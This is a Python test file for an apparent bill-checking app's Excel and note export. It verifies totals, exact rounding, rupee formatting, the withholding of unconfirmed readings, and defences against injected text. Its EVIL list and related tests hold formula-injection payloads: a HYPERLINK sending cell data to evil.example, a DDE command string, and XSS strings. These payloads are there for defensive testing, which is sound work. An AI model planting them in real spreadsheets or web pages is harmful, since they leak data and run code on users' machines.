"""The Excel file: worked out again by another program, fed with text that wants to be a formula, and searched for readings that nobody has confirmed."""
import gzip, importlib.util, io, json, re, tempfile, zipfile
from decimal import Decimal as D
from functools import lru_cache
from pathlib import Path
import formulas, pytest
from openpyxl import Workbook, load_workbook
from milaan import samples
from milaan.engine import CheckOut
from milaan.export import address, indian, note, workbook
from milaan.jobs.flow import Solved, View
from milaan.jobs.policy import money, totals
from milaan.saved_engine import SavedEngine
from milaan.types import BillLine, Box, Candidate, Check, Figure, Page, Paper, PaperKind, Progress, Proof, Question, Result, Row, State

EVIL = ['=HYPERLINK("http://evil.example/?"&A1,"open")', "=1+1", "+1+1", "-1+1", "@SUM(1)", "\t=1+1", "\r=1+1", "=cmd|' /C calc'!A0", "http://evil.example/x", "<script>alert(1)</script>", "a\x00b\x07", "x" * 40000]


def bill(lines, checks=(), papers=(), name="Ward 12", questions=()):
    v = View({"id": "prj_1", "name": name, "pack": "construction", "release": "r0001", "trace_id": "0" * 32, "state_no": 1}, Solved(list(papers), CheckOut(lines=list(lines), checks=list(checks)), list(questions)), list(lines), list(checks), Progress(stage="done", done=1, total=1), 0, [], set(), {"no": 1}); return v


def line(i, q, m, r, a, amount, pay, result=Result.PASS, **k):
    d = lambda x: None if x is None else D(x)
    return BillLine(id=f"l{i}", item_no=str(i), description=k.pop("description", "x"), unit=k.pop("unit", "cum"), claimed_qty=d(q), measured_qty=d(m), claimed_rate=d(r), agreed_rate=d(a), claimed_amount=d(amount), payable_amount=d(pay), result=result, reason=k.pop("reason", "because"), **k)


def worked_out(data: bytes, tmp_path) -> dict:
    """Every cell, calculated by the `formulas` package, which knows nothing of our code."""
    p = tmp_path / "x.xlsx"; p.write_bytes(data); s = formulas.ExcelModel().loads(str(p)).finish().calculate()
    return {k.split("]")[1].replace("'", ""): v.value[0, 0] for k, v in s.items() if hasattr(v, "value") and v.value.shape == (1, 1)}


links = lambda data: {f"{c.hyperlink.target}#{c.hyperlink.location}" for ws in load_workbook(io.BytesIO(data)) for row in ws for c in row if c.hyperlink}


@lru_cache
def sample(name: str) -> View:
    """A sample bill, from its saved readings through the whole engine. The pages of the school bill are taken as they stood after straightening, so its papers are not needed."""
    s = next(x for x in samples.listed() if x["id"] == name); E = SavedEngine(); kept = Path(__file__).parents[2] / f"demo/real/{name}.pages.json.gz"
    with tempfile.TemporaryDirectory() as d:
        P = [Page(**x["page"]) for x in json.loads(gzip.decompress(kept.read_bytes()))] if kept.exists() else [g for n, data in samples.papers(name)[1] for g in E.prepare(n.split(".")[0], n, data, d)]
        papers = E.assemble(name, s["pack"], P, [E.read(g) for g in P], []); out = E.check(s["pack"], papers)
    return bill(out.lines, out.checks, papers, s["name"], E.questions(papers, out))


def test_totals_in_excel_are_our_totals(clerk, engineer, tmp_path):
    pid = clerk.full(); x = clerk.lines(pid); engineer.post(f"/lines/{x['1']['id']}/decision", {"decision": "accept", "reason": "=1+1"}); engineer.post(f"/lines/{x['5']['id']}/decision", {"decision": "hold", "reason": "wait"}); engineer.post(f"/lines/{x['3']['id']}/decision", {"decision": "hold"})
    p = clerk.get(f"/projects/{pid}"); c = worked_out(clerk.get(f"/projects/{pid}/export.xlsx").content, tmp_path)
    assert [f"{c[f'SUMMARY!B{r}']:.2f}" for r in (3, 4, 5, 6)] == [f"{D(p[k]):.2f}" for k in ("claimed", "payable", "held", "waiting")]


def test_every_kind_of_line_gives_the_same_money(tmp_path):
    rows = [("7.5", "7.5", "10", "10", "75.00", "75.00"), ("7.5", "5", "10", "10", "75.00", "50.00"), ("7.5", None, "10", None, "75.00", None), ("1", "1", "1", "1", "10.00", "12.00"), ("1", "1", "1", "1", "-5.00", None)]
    lines = [line(f"{n}{r[:2]}{(d or 'no')[:2]}", *x, Result(r), decision=d, decision_reason="r" if d else None) for n, x in enumerate(rows) for r in ("pass", "hold", "ask", "cannot_check", "note") for d in (None, "paid", "held", "accepted_with_reason")]
    checks = [Check(id="w", rule="advance", stage="final_bill", result=Result.HOLD, title="t", steps=[], rupees=D("333.33")), Check(id="w2", rule="n", stage="final_bill", result=Result.ASK, title="t", steps=[], rupees=D("9999"))]
    c = worked_out(workbook(bill(lines, checks), "https://x"), tmp_path)
    for r, x in enumerate(lines, 2): assert [round(float(c[f"BILL!{k}{r}"]), 2) for k in "PQR"] == [float(m) for m in money(x)], (x.result, x.decision, x.claimed_amount, x.payable_amount)
    t = totals(lines, checks); assert [round(float(c[f"SUMMARY!B{r}"]), 2) for r in (3, 4, 5, 6)] == [float(t[k]) for k in ("claimed", "payable", "held", "waiting")] and t["claimed"] == t["payable"] + t["held"] + t["waiting"]


def test_products_round_exactly(tmp_path):
    """Halves are where ordinary Excel formulas go wrong: 1.005 x 1 must be 1.01."""
    from decimal import ROUND_HALF_UP
    import random
    rnd = random.Random(7); pairs = [("1.005", "1"), ("2.675", "1.00"), ("985.615", "412.50"), ("0.145", "10.00"), ("1.115", "100"), ("12.345", "0.10"), ("3", "7")] + [(f"{rnd.randint(1, 10**7) / 1000:.3f}", f"{rnd.randint(1, 10**6) / 100:.2f}") for _ in range(120)]
    c = worked_out(workbook(bill([line(n, q, q, r, r, "1", "1") for n, (q, r) in enumerate(pairs)]), "https://x"), tmp_path)
    for n, (q, r) in enumerate(pairs, 2): assert f"{c[f'BILL!I{n}']:.2f}" == str((D(q) * D(r)).quantize(D("0.01"), ROUND_HALF_UP)), (q, r)


def test_decimals_are_written_digit_for_digit():
    vals = ["0.1", "1036562.86", "0.070", "123456789012.345", "99999999999999.9"]; data = workbook(bill([line(n, v, v, "1", "1", "1", "1") for n, v in enumerate(vals)]), "https://x"); ws = load_workbook(io.BytesIO(data))["Bill"]
    assert [D(str(ws.cell(r, 4).value)) for r in range(2, 7)] == [D(v) for v in vals] and ws["D4"].number_format == "0.000"   # 0.070 keeps its last zero
    long = "1234567890.1234567"; ws = load_workbook(io.BytesIO(workbook(bill([line(1, long, long, "1", "1", "1", "1")]), "https://x")))["Bill"]; assert ws["D2"].value == long and ws["D2"].data_type == "s"   # more digits than Excel can hold stay text


def test_page_text_never_becomes_a_formula_or_a_link():
    lines = [line(n, "1", "1", "1", "1", "1.00", "1.00", Result.HOLD, description=e, unit=e, reason=e, check_ids=[f"c{n}"], decision="held", decided_by=e, decision_reason=e) for n, e in enumerate(EVIL)]
    checks = [Check(id=f"c{n}", rule=e, stage="x", line_id=f"l{n}", result=Result.HOLD, title=e, steps=[e, e], figures=[f"f{n}"]) for n, e in enumerate(EVIL)]
    rows = [Row(id=f"r{n}", paper_id="p", page_id="pg", order=n, kind="note", item_no=e, figures={"q": Figure(id=f"f{n}", field=e, text=e, state=State.REVIEW, blocker=e, box=Box(page_id='pg"/../=1+1', x0=0, y0=0, x1=1, y1=1))}) for n, e in enumerate(EVIL)]
    data = workbook(bill(lines, checks, [Paper(id="p", project_id="prj_1", kind="other", title="=1+1", page_ids=["pg"], rows=rows)], name="=1+1"), "https://milaan.example"); wb = load_workbook(io.BytesIO(data))
    ours = ("=ROUND(", "=IF("); live = [c.value for ws in wb for row in ws for c in row if c.data_type == "f"]; assert live and all(v.startswith(ours) and "evil" not in v and "cmd" not in v and "1+1" not in v for v in live)
    assert links(data) == {"https://milaan.example/#/p/prj_1/page/pg%22%2F..%2F%3D1%2B1"}
    assert wb["Bill"]["B3"].value == "=1+1" and wb["Bill"]["B3"].data_type == "s" and wb["Bill"]["B3"].quotePrefix
    z = zipfile.ZipFile(io.BytesIO(data)); assert not [n for n in z.namelist() if "external" in n.lower() or "vba" in n.lower() or "dde" in n.lower()]


def test_note_escapes_page_text_and_stays_on_facts():
    v = bill([line(1, "2", "1", "10", "10", "20.00", "10.00", Result.HOLD, description="<script>alert(1)</script>", check_ids=["c"])], [Check(id="c", rule="x", stage="x", line_id="l1", result=Result.HOLD, title="<img src=x onerror=alert(1)>", steps=["a"], rupees=D("10"))], name="<b>W</b>")
    n = note(v); assert "<script>" not in n["html"] and "<img" not in n["html"] and "<b>W" not in n["html"] and "DRAFT" in n["text"] and "Rs 10.00 held" in n["text"]


def test_rupees_the_indian_way(): assert [indian(D(x)) for x in ("0", "999.5", "1000", "3902124", "123456789.05", "-1500")] == ["0.00", "999.50", "1,000.00", "39,02,124.00", "12,34,56,789.05", "-1,500.00"]


def test_a_link_opens_the_page_in_the_app(clerk, ward):
    """The server of these tests is reached at https://milaan.example."""
    L = links(clerk.http.get(f"/projects/{ward}/export.xlsx").content); start = f"https://milaan.example/#/p/{ward}/page/"; assert len(L) > 5 and all(x.startswith(start) for x in L)
    for x in L: assert clerk.get(f"/pages/{x.removeprefix(start)}")["page"]["id"] == x.removeprefix(start)


@pytest.mark.parametrize("ours", ["http://localhost:8124", "http://LOCALHOST", "http://milaan.localhost:8080", "http://127.0.0.1:8000/", "https://127.8.9.1", "http://[::1]:8124", "http://[::ffff:127.0.0.1]:80", "http://0.0.0.0:8000", "", "milaan.example", "ftp://milaan.example"])
def test_an_address_of_this_machine_alone_gives_no_link(ours):
    v = bill([line(1, "1", "1", "1", "1", "1.00", "1.00", check_ids=["c"])], [Check(id="c", rule="x", stage="x", line_id="l1", result=Result.PASS, title="t", steps=[], figures=["f"])],
             [Paper(id="p", project_id="prj_1", kind="other", title="Measurement book 7", page_ids=["pg"], rows=[Row(id="r", paper_id="p", page_id="pg", order=0, kind="total", figures={"q": Figure(id="f", field="q", text="1", state=State.ACCEPT, box=Box(page_id="pg", x0=0, y0=0, x1=1, y1=1))})])])
    data = workbook(v, ours); wb = load_workbook(io.BytesIO(data)); assert not links(data) and wb["Bill"]["S2"].value == wb["Checks"]["G2"].value == wb["Figures"]["J2"].value == "Measurement book 7, sheet 1"
    z = zipfile.ZipFile(io.BytesIO(data)); assert not [n for n in z.namelist() if b"/api/pages" in z.read(n) or b"page/pg" in z.read(n)]
    assert links(workbook(v, "https://milaan.example/office/")) == {"https://milaan.example/office/#/p/prj_1/page/pg"} and address("http://192.168.1.20:8080/") == "http://192.168.1.20:8080" and address("http://[fd00::7]:8080") == "http://[fd00::7]:8080"


@pytest.mark.parametrize("name", ["freight", "village", "school"])
def test_an_open_figure_of_a_sample_bill_shows_no_reading_anywhere(name):
    """The person who is asked about a figure may have this file on the desk."""
    v = sample(name); wb = load_workbook(io.BytesIO(workbook(v, "https://milaan.example"))); F, B = wb["Figures"], wb["Bill"]; shut = [(r, f) for r, (f, _, _) in enumerate(v.solved.figures.values(), 2) if f.state in (State.REVIEW, State.CANNOT_READ)]
    assert sum(bool(f.text) for _, f in shut) >= {"freight": 24, "village": 60, "school": 180}[name]      # enough of them to look at. The exact number differs by a few between processors
    for r, f in shut: assert F.cell(r, 5).value == F.cell(r, 7).value == ("open" if f.state == State.REVIEW else "can't read") and F.cell(r, 6).value is None and F.cell(r, 8).value, (r, f)
    for r, x in enumerate(v.lines, 2): assert (B.cell(r, 5).value == "open") == (x.result == Result.ASK or x.measured_qty is None and x.result not in (Result.PASS, Result.NOTE)), x.item_no
    # a number that only open figures have must stand in no cell and not in the note. Names of papers, the contractor's own description of the work, and sums of accepted figures are not such readings
    cells = [str(c.value) for ws in wb for row in ws for c in row if c.value is not None and c.data_type != "f" and not (ws.title == "Bill" and c.column == 2)] + list(note(v).values()); text = "\n".join(cells).replace(",", "")
    for p in v.solved.papers:
        for t in filter(None, (p.title, p.number)): text = text.replace(t.replace(",", ""), "")
    assert "it may be" not in text; plain = lambda t: t.replace(",", "").strip()
    known = " ".join(plain(t) for f, _, _ in v.solved.figures.values() if f.state == State.ACCEPT for t in (f.text, str(f.value)) if t); sums = {D(x) for x in re.findall(r"(?:rows added: |add up to (?:Rs )?)(\d+(?:\.\d+)?)", text)}
    ours = {t for _, f in shut for t in map(plain, filter(None, [f.text, *(c.text for c in f.candidates)])) if len(t) > 3 and re.search(r"\d", t) and t not in known and not (re.fullmatch(r"\d+(\.\d+)?", t) and D(t) in sums)}
    assert len(ours) > {"freight": 15, "village": 5, "school": 100}[name] and not [t for t in ours if re.search(rf"(?<![\w.]){re.escape(t)}(?!\w|\.\d)", text)]


@pytest.mark.parametrize("name, sums", [("school", ("1901288", "411354", "3109", "1486825")), ("freight", ("81823.10", "44641.50", "13350.40", "23831.20")), ("village", None)])
def test_the_sums_of_the_sample_bills_stay_right_with_open_figures_left_out(name, sums, tmp_path):
    v = sample(name); t = totals(v.lines, v.checks); c = worked_out(workbook(v, "https://x"), tmp_path); got = [round(D(float(c[f"SUMMARY!B{r}"])), 2) for r in (3, 4, 5, 6)]
    assert got == [t[k] for k in ("claimed", "payable", "held", "waiting")] == [D(x) for x in sums or got] and got[0] == sum(got[1:])
    if name == "village": assert load_workbook(io.BytesIO(workbook(v, "")))["Bill"]["F6"].value == "open"       # the rate of item 5 on the bill itself


def test_what_leads_to_a_reading_is_left_out_too(tmp_path):
    """The reason, the steps of a check, the proof of a neighbour, the item under an open heading, and a question that names two readings."""
    fig = lambda i, k, t, state=State.REVIEW, **m: Figure(id=i, field=k, text=t, value=D(t), state=state, **m); why = "it may be 6.68 or 6.69"
    book = Paper(id="b", project_id="prj_1", kind=PaperKind.MEASUREMENT_BOOK, title="Book", page_ids=["pg"], rows=[
        Row(id="h", paper_id="b", page_id="pg", order=0, kind="note", item_no="77", figures={"item_no": fig("h.i", "item_no", "77", blocker="nothing else on paper names the item")}),
        Row(id="m", paper_id="b", page_id="pg", order=1, kind="measurement", item_no="77", figures={"length": fig("m.l", "length", "6.68", blocker=why, candidates=[Candidate(text="6.69", p=.4)]), "breadth": fig("m.b", "breadth", "2.00", State.ACCEPT, proofs=[Proof(kind="row_product", text="6.68 x 2.00 = 13.36")])})])
    paper = Paper(id="r", project_id="prj_1", kind=PaperKind.RUNNING_BILL, title="Bill", page_ids=["p2"], rows=[Row(id="l1", paper_id="r", page_id="p2", order=0, kind="bill_line", item_no="1", figures={"amount": fig("l1.a", "amount", "4321.00", blocker="no sum covers it")})])
    L = [line(1, "2", "13.36", "10", "10", None, None, Result.ASK, check_ids=["c"], reason=f"The length is open ({why})"), line(2, "1", "1", "5", "5", "5.00", "5.00")]
    ask = Question(id="page:pg:length:m.l", figure_id="m.l", crop_url="", context_url="", text="On page 4, 6 rows have the same doubt. Is the length 6.68 or 6.69?", rupees=D(5), settles=6, options=["6.68", "6.69"], applies_to=["m.l"])
    v = bill(L, [Check(id="c", rule="row_product", stage="measurement", line_id="l1", result=Result.HOLD, title="t", steps=[f"Not proved yet: length, row 1 ({why})."], figures=["m.l", "l1.a"])], [book, paper], questions=[ask])
    data = workbook(v, "https://x"); wb = load_workbook(io.BytesIO(data)); text = "\n".join(str(c.value) for ws in wb for row in ws for c in row) + note(v)["text"]
    assert not [x for x in ("6.68", "6.69", "77", "4321", "13.36 ") if x in text] and "more than one reading is likely" in wb["Checks"]["E2"].value and "(open) x 2.00 = 13.36" in text and wb["Open questions"]["A2"].value == "6 rows have the same doubt. What length do they show?"
    assert [wb["Bill"][k].value for k in ("D2", "E2", "F2", "H2")] == [2, "open", 10, "open"] and [wb["Figures"].cell(r, 3).value for r in (2, 3, 4)] == ["open"] * 3 and wb["Figures"]["C5"].value == "1"
    c = worked_out(data, tmp_path); t = totals(L, v.checks); assert [float(c[f"SUMMARY!B{r}"]) for r in (3, 4, 5, 6)] == [float(t[k]) for k in ("claimed", "payable", "held", "waiting")] == [5, 5, 0, 0]


def test_the_first_sheet_says_that_later_answers_are_not_in_the_file():
    S = load_workbook(io.BytesIO(workbook(bill([line(1, "1", "1", "1", "1", "1.00", "1.00")]), "")))["Summary"]; assert "answers and decisions that came after this result" in {r[0].value: r[1].value for r in S.iter_rows(min_row=8)}["Not in this file"]


def test_the_recording_for_the_website_takes_only_links_to_its_own_pages():
    s = importlib.util.spec_from_file_location("recorder", Path(__file__).parents[2] / "samples/record.py"); r = importlib.util.module_from_spec(s); s.loader.exec_module(r)
    v = bill([], papers=[Paper(id="p", project_id="prj_1", kind="other", title="Book", page_ids=["pg"], rows=[Row(id="r", paper_id="p", page_id="pg", order=0, kind="total", figures={"q": Figure(id="f", field="q", text="1", state=State.ACCEPT, box=Box(page_id="pg", x0=0, y0=0, x1=1, y1=1))})])])
    assert r.links(workbook(v, "https://site.example"), "https://site.example/", "prj_1", {"pg": {}}) == 1 and r.links(workbook(v, "http://localhost:8124"), "http://localhost:8124", "prj_1", {"pg": {}}) == 0
    for site, pages in (("https://other.example", {"pg": {}}), ("https://site.example", {"another": {}})):
        with pytest.raises(AssertionError): r.links(workbook(v, "https://site.example"), site, "prj_1", pages)
